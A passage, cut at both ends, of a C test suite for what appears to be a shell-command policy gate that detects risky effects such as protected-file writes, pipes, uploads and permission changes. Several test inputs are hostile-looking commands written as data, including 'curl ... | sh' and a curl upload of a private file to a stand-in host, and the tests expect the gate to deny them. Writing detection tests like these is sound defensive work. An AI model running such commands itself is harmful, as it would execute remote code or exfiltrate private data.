      SHELL_DEP_LAUNCH_STDIN_UNKNOWN,
      SHELL_DEP_LAUNCH_STDIN_INHERITED,
      SHELL_DEP_LAUNCH_STDIN_NO_READ,
      0x8000,
      SHELL_DEP_LAUNCH_STDIN_PIPE | SHELL_DEP_LAUNCH_STDIN_UNKNOWN,
  };
  for (size_t j = 0; j < sizeof masks / sizeof masks[0]; ++j) {
    sg_effect_rule_t invalid = rule;
    invalid.first.allowed_stdin_routes = masks[j];
    CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  }
  sg_effect_rule_t invalid = rule;
  invalid.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second = invalid.first;
  invalid.join = SG_EFFECT_JOIN_SCOPE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check_with_limits(gate, "worker --batch <params", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 982);
  sg_effect_rule_t cwd = {
      .id = 984,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_CWD_IS,
                .path = "/elsewhere",
                .path_length = sizeof("/elsewhere") - 1,
                .owner_policy = worker},
  };
  CHECK(sg_gate_set_effect_rules(gate, &cwd, 1) == SG_OK);
  check(gate, "worker --batch", SG_EFFECT_MATCH, SG_VERDICT_DENY, 984);
  check(gate, "exit 0; worker --batch", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "false && worker --batch", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_rule_t aux = {
      .id = 985,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_AUX_FD_LACKS_FILE,
                .path = "/project/private-data",
                .path_length = sizeof("/project/private-data") - 1,
                .owner_policy = worker},
  };
  limits.capture_launch_fds = true;
  CHECK(sg_gate_set_effect_rules(gate, &aux, 1) == SG_OK);
  check_with_limits(gate, "worker --batch 3<private-data", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 985);
  check_with_limits(gate, "exit 0; worker --batch", &limits, SG_EFFECT_NO_MATCH,
                    0, 0);
  check_with_limits(gate, "exit 0; worker --batch 3<private-data", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  /* A higher descriptor is still outside the setup certificate. */
  check_with_limits(gate, "exit 0; worker --batch 10<private-data", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 985);
  check_with_limits(gate, "worker --batch 3<public-data", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  /* Independently check all nonempty subsets of the three exercised
   * route classes against each known source and the file/document join. */
  static const char *fixtures[] = {
      "worker --batch <params",
      "worker --batch <<<params",
      "producer | worker --batch",
      ("if probe; then exec <left || exit 1; "
       "else exec <<<right || exit 1; fi; worker --batch"),
      "worker --batch",
  };
  static const uint8_t expected[] = {
      SHELL_DEP_LAUNCH_STDIN_FILE,
      SHELL_DEP_LAUNCH_STDIN_DOCUMENT,
      SHELL_DEP_LAUNCH_STDIN_PIPE,
      SHELL_DEP_LAUNCH_STDIN_FILE | SHELL_DEP_LAUNCH_STDIN_DOCUMENT,
      SHELL_DEP_LAUNCH_STDIN_INHERITED,
  };
  for (uint16_t mask = 1; mask < 8; ++mask) {
    rule.first.allowed_stdin_routes = mask;
    CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
    for (size_t j = 0; j < sizeof expected / sizeof expected[0]; ++j) {
      unsigned allowed = 0, forbidden = 0;
      for (unsigned bit = 1; bit <= SHELL_DEP_LAUNCH_STDIN_INHERITED;
           bit <<= 1) {
        if (expected[j] & bit) {
          allowed += !!(mask & bit);
          forbidden += !(mask & bit);
        }
      }
      sg_effect_status_t state =
          forbidden ? (allowed ? SG_EFFECT_UNKNOWN : SG_EFFECT_MATCH)
                    : SG_EFFECT_NO_MATCH;
      check_with_limits(gate, fixtures[j], &limits, state,
                        forbidden ? SG_VERDICT_DENY : 0, forbidden ? 982 : 0);
    }
  }
  sg_gate_free(gate);
  st_policy_free(worker);
  st_policy_free(commands);
}

static void test_declared_pipe_producer(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("worker --batch");
  add_command_pattern(commands, "feed");
  add_command_pattern(commands, "other");
  add_command_pattern(commands, "relay");
  add_command_pattern(commands, "worker --skip");
  add_command_pattern(commands, "command worker --batch");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "exit 0");
  st_policy_t *worker = command_policy("worker --batch");
  add_command_pattern(worker, "command worker --batch");
  st_policy_t *producer = command_policy("feed");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_stdin = true;
  sg_effect_rule_t rule = {
      .id = 986,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_STDIN_PIPE_FROM,
                .owner_policy = worker,
                .peer_policy = producer},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "feed | worker --batch", &limits, SG_EFFECT_NO_MATCH,
                    0, 0);
  sg_effect_result_t got =
      check_with_limits(gate, "other | worker --batch", &limits,
                        SG_EFFECT_MATCH, SG_VERDICT_DENY, 986);
  CHECK(got.first_edge < graph.edge_count);
  const shell_dep_edge_t *edge = &graph.edges[got.first_edge];
  CHECK(edge->type == SHELL_EDGE_PIPE && edge->source_fd == 1 &&
        edge->target_fd == 0 && edge->to == got.first_owner &&
        edge->from == got.second_owner);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 986);
  check_with_limits(gate, "feed; worker --batch", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 986);
  check_with_limits(gate, "worker --batch <params", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 986);
  check_with_limits(gate, "feed; other | worker --batch", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 986);
  check_with_limits(gate, "feed >sink | worker --batch", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 986);
  check_with_limits(gate, "feed | worker --batch <params", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 986);
  check_with_limits(gate, "feed | worker --batch 0<&-", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 986);
  check_with_limits(gate, "feed |& worker --batch", &limits, SG_EFFECT_NO_MATCH,
                    0, 0);
  check_with_limits(gate, "feed 2>&1 >sink | worker --batch", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 986);
  sg_effect_rule_t isolate = {
      .id = 987,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_PIPE_STDOUT_ONLY,
      .first = {.kind = SG_EFFECT_PIPE_STDOUT_TO_STDIN,
                .owner_policy = producer,
                .peer_policy = worker},
  };
  const sg_effect_rule_t combined[] = {rule, isolate};
  CHECK(sg_gate_set_effect_rules(gate, combined, 2) == SG_OK);
  check_with_limits(gate, "feed |& worker --batch", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 987);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "feed | relay | worker --batch", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 986);
  check_with_limits(gate, "relay | feed | worker --batch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ feed; } | worker --batch", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 986);
  check_with_limits(gate, "feed | { worker --batch; }", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 986);
  check_with_limits(gate, "feed | worker --batch 3<&0 0<&3 3<&-", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "feed 3>&1 >sink 1>&3 3>&- | worker --batch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "feed | worker --batch 3<&0 0<&3 <params", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 986);
  check_with_limits(gate, "command worker --batch <params", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 986);
  check_with_limits(gate, "command worker --batch", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 986);
  check_with_limits(gate, "feed | command worker --batch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "feed | worker --batch <\"$input\"", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 986);
  sg_effect_result_t wrong_search_peer =
      check_with_limits(gate, "other | command worker --batch", &limits,
                        SG_EFFECT_MATCH, SG_VERDICT_DENY, 986);
  CHECK(wrong_search_peer.first_edge < graph.edge_count);
  CHECK(graph.edges[wrong_search_peer.first_edge].source_fd == 1);
  check_with_limits(gate, "relay | feed | command worker --batch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "feed | relay | command worker --batch", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 986);
  check_with_limits(gate, "feed | command worker --batch <params", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 986);
  check_with_limits(gate, "feed >sink | command worker --batch", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 986);
  check_with_limits(gate, "feed |& command worker --batch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "{ feed; } | command worker --batch", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 986);
  const char missing_search[] = "feed | command worker --batch";
  CHECK(shell_dep_graph_parse(missing_search, sizeof missing_search - 1u,
                              "/project", NULL, &graph) == SHELL_DEP_OK);
  sg_effect_result_t no_capture;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &no_capture) ==
        SG_OK);
  CHECK(no_capture.status == SG_EFFECT_UNKNOWN && no_capture.rule_id == 986);
  const char missing[] = "feed | worker --batch";
  CHECK(shell_dep_graph_parse(missing, sizeof missing - 1u, "/project", NULL,
                              &graph) == SHELL_DEP_OK);
  sg_effect_result_t absent;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &absent) == SG_OK);
  CHECK(absent.status == SG_EFFECT_UNKNOWN && absent.rule_id == 986);
  CHECK(absent.first_edge == UINT32_MAX && absent.second_owner == UINT32_MAX);
  check_with_limits(gate, "other | worker --skip", &limits, SG_EFFECT_NO_MATCH,
                    0, 0);
  check_with_limits(gate, "feed", &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "exit 0; worker --batch", &limits, SG_EFFECT_NO_MATCH,
                    0, 0);
  check_with_limits(gate, "false && worker --batch", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_HERESTRING) == SG_OK);
  check_with_limits(gate, "feed | worker --batch <<<local", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 986);
  check_with_limits(gate, "worker --batch <<<local", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 986);
  check_with_limits(gate, "feed | worker --batch; feed | worker --batch",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "feed | worker --batch; other | worker --batch",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 986);
  check_with_limits(gate, "feed | worker --batch; worker --batch", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 986);
  sg_effect_rule_t invalid = rule;
  invalid.first.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.peer_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.allowed_stdin_routes = SHELL_DEP_LAUNCH_STDIN_FILE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second = invalid.first;
  invalid.join = SG_EFFECT_JOIN_SCOPE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check_with_limits(gate, "other | worker --batch", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 986);
  st_policy_t *other_source = command_policy("other");
  sg_effect_rule_t rules[3] = {rule, rule, rule};
  rules[0].id = 988;
  rules[1].id = 989;
  rules[2].id = 990;
  rules[2].first.peer_policy = other_source;
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  check_with_limits(gate, "feed | worker --batch", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 990);
  check_with_limits(gate, "other | worker --batch", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 988);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(other_source);
  got = check_with_limits(gate, "feed >sink | worker --batch", &limits,
                          SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 986);
  CHECK(got.first_edge == UINT32_MAX && got.second_owner == UINT32_MAX);
  CHECK(graph.nodes[got.first_owner].cmd.launch_stdin_routes ==
        SHELL_DEP_LAUNCH_STDIN_PIPE);
  /* Compare the topology index to known original endpoint bindings. In
   * particular, an original pair surviving only at fd 0 is not a witness. */
  static const struct {
    const char *source;
    bool direct;
  } topology[] = {
      {"feed | worker --batch", true},
      {"other | worker --batch", true},
      {"feed 3>&1 >sink 1>&3 3>&- | worker --batch", true},
      {"feed >sink | worker --batch", false},
      {"feed | worker --batch <params", false},
      {"{ feed; } | worker --batch", false},
  };
  for (size_t j = 0; j < sizeof topology / sizeof topology[0]; ++j) {
    CHECK(shell_dep_graph_parse(topology[j].source, strlen(topology[j].source),
                                "/project", &limits, &graph) == SHELL_DEP_OK);
    shell_dep_pipe_streams_t streams;
    uint16_t direct[SHELL_DEP_MAX_NODES];
    shell_dep_pipe_streams_build(&graph, &streams);
    shell_dep_pipe_direct_stdin_sources(&graph, &streams, direct);
    unsigned found = 0;
    for (uint32_t owner = 0; owner < graph.node_count; ++owner) {
      if (!direct[owner])
        continue;
      CHECK(direct[owner] <= graph.edge_count);
      const shell_dep_edge_t *source_edge = &graph.edges[direct[owner] - 1u];
      CHECK(source_edge->to == owner && source_edge->source_fd == 1 &&
            source_edge->target_fd == 0);
      CHECK(graph.nodes[owner].cmd.token_lens[0] == sizeof("worker") - 1u &&
            !memcmp(graph.nodes[owner].cmd.tokens[0], "worker",
                    sizeof("worker") - 1u));
      ++found;
    }
    CHECK(found == (unsigned)topology[j].direct);
  }
  sg_gate_free(gate);
  st_policy_free(producer);
  st_policy_free(worker);
  st_policy_free(commands);
}

static void test_paths_and_atomic_install(sg_gate_t *gate) {
  char path[] = "/project/protected";
  sg_effect_rule_t rules[] = {
      {.id = 10,
       .outcome = SG_VERDICT_REVIEW,
       .first = {.kind = SG_EFFECT_FILE_OUTPUT}},
      {.id = 11,
       .outcome = SG_VERDICT_DENY,
       .first = {.kind = SG_EFFECT_FILE_OUTPUT,
                 .path = path,
                 .path_length = sizeof(path) - 1}},
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  path[9] = '?'; /* The compiled plan does not borrow path text. */
  check(gate, "echo x >./protected", SG_EFFECT_MATCH, SG_VERDICT_DENY, 11);
  check(gate, "echo x >>protected", SG_EFFECT_MATCH, SG_VERDICT_DENY, 11);
  check(gate, "echo x >protected >elsewhere", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        11);
  check(gate, "echo x >elsewhere", SG_EFFECT_MATCH, SG_VERDICT_REVIEW, 10);
  check(gate, "echo /project/protected", SG_EFFECT_NO_MATCH, 0, 0);
  rules[1].id = 10;
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_ERR_INVALID);
  check(gate, "echo x >protected", SG_EFFECT_MATCH, SG_VERDICT_DENY, 11);
  sg_test_alloc_fail_at(1);
  CHECK(sg_gate_set_effect_rules(gate, rules, 1) == SG_ERR_MEMORY);
  sg_test_alloc_reset();
  check(gate, "echo x >protected", SG_EFFECT_MATCH, SG_VERDICT_DENY, 11);

  rules[1].id = 11;
  path[9] = 'p';
  CHECK(sg_gate_set_effect_rules(gate, rules + 1, 1) == SG_OK);
  check(gate, "echo x >\"$target\"", SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 11);

  const char *src = "echo x >protected";
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.max_edges = 1;
  CHECK(shell_dep_graph_parse(src, strlen(src), "/project", &limits, &graph) ==
        SHELL_DEP_ETRUNC);
  sg_effect_result_t effect = {.status = SG_EFFECT_MATCH};
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_ETRUNC, &effect) ==
        SG_ERR_TRUNC);
  CHECK(effect.status == SG_EFFECT_NOT_EVALUATED);
}

static void test_pipe(sg_gate_t *gate) {
  st_policy_t *producer = command_policy("echo x");
  st_policy_t *consumer = command_policy("cat");
  sg_effect_rule_t rule = {.id = 40,
                           .outcome = SG_VERDICT_DENY,
                           .first = {.kind = SG_EFFECT_PIPE,
                                     .owner_policy = producer,
                                     .peer_policy = consumer}};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "echo 'x' | cat", SG_EFFECT_MATCH, SG_VERDICT_DENY, 40);
  check(gate, "echo x; cat", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "echo x | head; cat", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "echo \"$value\" | cat", SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW,
        40);
  /* A false endpoint constraint dominates an unknown endpoint. */
  check(gate, "echo \"$value\" | head", SG_EFFECT_NO_MATCH, 0, 0);
  rule.second = (sg_effect_clause_t){.kind = SG_EFFECT_FILE_OUTPUT,
                                     .path = "/project/protected",
                                     .path_length = 18};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.join = SG_EFFECT_JOIN_PEER_TO_OWNER;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "echo x | cat >protected", SG_EFFECT_MATCH, SG_VERDICT_DENY, 40);
  check(gate, "echo x | cat; echo x >protected", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
  st_policy_free(consumer);
  st_policy_free(producer);
}

static void test_join(sg_gate_t *gate) {
  sg_effect_rule_t rule = {.id = 34,
                           .outcome = SG_VERDICT_REVIEW,
                           .first = {.kind = SG_EFFECT_FILE_READ},
                           .second = {.kind = SG_EFFECT_FILE_OUTPUT_NONAPPEND},
                           .join = SG_EFFECT_JOIN_OWNER | SG_EFFECT_JOIN_FILE};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_result_t found =
      check(gate, "cat <doc >./doc", SG_EFFECT_MATCH, SG_VERDICT_REVIEW, 34);
  CHECK(found.first_edge != found.second_edge &&
        found.second_edge != UINT32_MAX);
  check(gate, "cat <doc >>doc", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cat <doc >other", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cat <doc; echo x >doc", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cat <doc >\"$target\"", SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW,
        34);
}

static void test_operand_roles(sg_gate_t *gate) {
  st_policy_t *upload_shape =
      command_policy("curl -q --data-binary * https://example.invalid");
  add_command_pattern(upload_shape,
                      "curl --disable --data-binary * https://example.invalid");
  st_policy_t *mode_shape = command_policy("chmod 0640 *");
  add_command_pattern(mode_shape, "chmod -- 640 *");
  add_command_pattern(mode_shape, "chmod 0600 *");
  sg_effect_operand_model_t upload_spec = upload_model(upload_shape);
  sg_effect_operand_model_t mode_spec = mode_model(mode_shape);
  sg_effect_rule_t rules[] = {
      {.id = 50,
       .outcome = SG_VERDICT_DENY,
       .first = {.kind = SG_EFFECT_REQUEST_BODY_FILE,
                 .operand_model = &upload_spec,
                 .path = "/project/private",
                 .path_length = sizeof("/project/private") - 1}},
      {.id = 51,
       .outcome = SG_VERDICT_DENY_ESCALATE,
       .first = {.kind = SG_EFFECT_PERMISSION_TARGET,
                 .operand_model = &mode_spec,
                 .path = "/project/private",
                 .path_length = sizeof("/project/private") - 1}},
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  sg_effect_result_t upload =
      check(gate, "curl -q --data-binary '@./private' https://example.invalid",
            SG_EFFECT_MATCH, SG_VERDICT_DENY, 50);
  CHECK(upload.first_edge == UINT32_MAX && upload.second_edge == UINT32_MAX &&
        upload.second_owner == UINT32_MAX &&
        graph.nodes[upload.first_owner].type == SHELL_NODE_CMD);
  check(
      gate,
      "curl --disable --data-binary @/project/private https://example.invalid",
      SG_EFFECT_MATCH, SG_VERDICT_DENY, 50);
  check(gate, "curl -q --data-binary @other https://example.invalid",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "curl -q --data-binary private https://example.invalid",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "curl -q --data-binary @- https://example.invalid <private",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "echo @private; true private", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "curl -q --data-binary \"@$file\" https://example.invalid",
        SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 50);
  check(gate, "curl --data-binary @private https://example.invalid",
        SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 50);
  check(gate, "curl -q --data-binary @private https://example.invalid extra",
        SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 50);
  check(gate, "curl -q --data-binary @private \"$url\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_REVIEW, 50);
  check(gate, "curl -q --data-binary @private 'https://example.invalid/{a,b}'",
        SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 50);
  check(gate,
        "curl -q --data-binary @private https://example.invalid;"
        "chmod 0640 ./private",
        SG_EFFECT_MATCH, SG_VERDICT_DENY_ESCALATE, 51);
  check(gate, "cd /elsewhere; chmod 0640 /project/private", SG_EFFECT_MATCH,
        SG_VERDICT_DENY_ESCALATE, 51);
  check(gate, "chmod -- 640 '/project/private'", SG_EFFECT_MATCH,
        SG_VERDICT_DENY_ESCALATE, 51);
  check(gate, "chmod 0640 other", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "chmod 0640 something/../private", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cd /elsewhere && chmod 0640 private", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cd /elsewhere; chmod 0640 private", SG_EFFECT_UNKNOWN,
        SG_VERDICT_REVIEW, 51);
  check(gate, "chmod u+w private", SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 51);
  check(gate, "chmod 06400 private", SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 51);
  check(gate, "chmod -R 0640 private", SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW,
        51);
  check(gate, "chmod 0640 \"$file\"", SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 51);
  check(gate, "command chmod 0640 private", SG_EFFECT_UNKNOWN,
        SG_VERDICT_REVIEW, 51);
  check(gate, "command \"$utility\" 0640 private", SG_EFFECT_UNKNOWN,
        SG_VERDICT_REVIEW, 51); /* Either installed role may be selected. */
  check(gate, "'/bin/chmod' 0640 private", SG_EFFECT_NO_MATCH, 0, 0);
  st_policy_t *mode = command_policy("chmod 0640 private");
  rules[1].first.owner_policy = mode;
  CHECK(sg_gate_set_effect_rules(gate, rules + 1, 1) == SG_OK);
  check(gate, "chmod 0640 private", SG_EFFECT_MATCH, SG_VERDICT_DENY_ESCALATE,
        51);
  check(gate, "chmod 0600 private", SG_EFFECT_NO_MATCH, 0, 0);

  /* Crossover: direct dataflow and typed operand witnesses share owner/file
   * joins, but a chmod operand never becomes a FILE_OUTPUT by itself. */
  rules[1].first.owner_policy = NULL;
  rules[1].second = (sg_effect_clause_t){.kind = SG_EFFECT_FILE_OUTPUT};
  rules[1].join = SG_EFFECT_JOIN_OWNER | SG_EFFECT_JOIN_FILE;
  CHECK(sg_gate_set_effect_rules(gate, rules + 1, 1) == SG_OK);
  sg_effect_result_t joined =
      check(gate, "chmod 0640 private >private", SG_EFFECT_MATCH,
            SG_VERDICT_DENY_ESCALATE, 51);
  CHECK(joined.first_owner == joined.second_owner &&
        joined.first_edge == UINT32_MAX &&
        joined.second_edge < graph.edge_count);
  check(gate, "chmod 0640 private >other", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "echo x >private; chmod 0640 private", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "chmod 0640 private", SG_EFFECT_NO_MATCH, 0, 0);
  rules[1].first.path = NULL;
  rules[1].first.path_length = 0;
  rules[1].second = (sg_effect_clause_t){0};
  rules[1].join = 0;
  CHECK(sg_gate_set_effect_rules(gate, rules + 1, 1) == SG_OK);
  check(gate, "cd /elsewhere; chmod 0640 private", SG_EFFECT_MATCH,
        SG_VERDICT_DENY_ESCALATE, 51); /* The role does not depend on CWD. */
  CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
  st_policy_free(mode);
  st_policy_free(mode_shape);
  st_policy_free(upload_shape);
}

static void test_five_policies(sg_gate_t *gate) {
  st_policy_t *fetch = command_policy("curl https://example.invalid");
  st_policy_t *interpreter = command_policy("sh");
  st_policy_t *upload_shape =
      command_policy("curl -q --data-binary * https://example.invalid");
  st_policy_t *mode_shape = command_policy("chmod 0640 *");
  sg_effect_operand_model_t upload_spec = upload_model(upload_shape);
  sg_effect_operand_model_t mode_spec = mode_model(mode_shape);
  const sg_effect_rule_t rules[] = {
      {.id = 100,
       .first = {.kind = SG_EFFECT_FILE_OUTPUT,
                 .path = "/project/protected",
                 .path_length = sizeof("/project/protected") - 1},
       .outcome = SG_VERDICT_DENY},
      {.id = 101,
       .first = {.kind = SG_EFFECT_PIPE,
                 .owner_policy = fetch,
                 .peer_policy = interpreter},
       .outcome = SG_VERDICT_DENY},
      {.id = 102,
       .first = {.kind = SG_EFFECT_REQUEST_BODY_FILE,
                 .operand_model = &upload_spec,
                 .path = "/project/private",
                 .path_length = sizeof("/project/private") - 1},
       .outcome = SG_VERDICT_DENY},
      {.id = 103,
       .first = {.kind = SG_EFFECT_PERMISSION_TARGET,
                 .operand_model = &mode_spec,
                 .path = "/project/protected",
                 .path_length = sizeof("/project/protected") - 1},
       .outcome = SG_VERDICT_DENY},
      {.id = 104,
       .first = {.kind = SG_EFFECT_FILE_READ},
       .second = {.kind = SG_EFFECT_FILE_OUTPUT_NONAPPEND},
       .join = SG_EFFECT_JOIN_OWNER | SG_EFFECT_JOIN_FILE,
       .outcome = SG_VERDICT_REVIEW},
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 5) == SG_OK);
  check(gate, "echo x >protected", SG_EFFECT_MATCH, SG_VERDICT_DENY, 100);
  check(gate, "curl https://example.invalid | sh", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 101);
  check(gate, "curl -q --data-binary '@private' https://example.invalid",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 102);
  check(gate, "chmod 0640 protected", SG_EFFECT_MATCH, SG_VERDICT_DENY, 103);
  check(gate, "cat <doc >./doc", SG_EFFECT_MATCH, SG_VERDICT_REVIEW, 104);
  check(gate, "echo protected private", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
  st_policy_free(mode_shape);
  st_policy_free(upload_shape);
  st_policy_free(interpreter);
  st_policy_free(fetch);
}

static void test_policy_defined_utility(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);

  /* This deliberately invented command, syntax and operand marker exist
   * only here. One immutable shape is reused for allowance and projection. */
  st_policy_t *shape = command_policy("demo_sender send *");
  char command[] = "demo_sender", prefix[] = "file=";
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = {command, sizeof(command) - 1},
      .file_prefix = {prefix, sizeof(prefix) - 1},
      .no_file = OPERAND_TEXT("file=memory"),
      .argument = 2,
  };
  sg_effect_rule_t rule = {
      .id = 105,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_REQUEST_BODY_FILE,
                .operand_model = &model,
                .path = "/project/private",
                .path_length = sizeof("/project/private") - 1},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
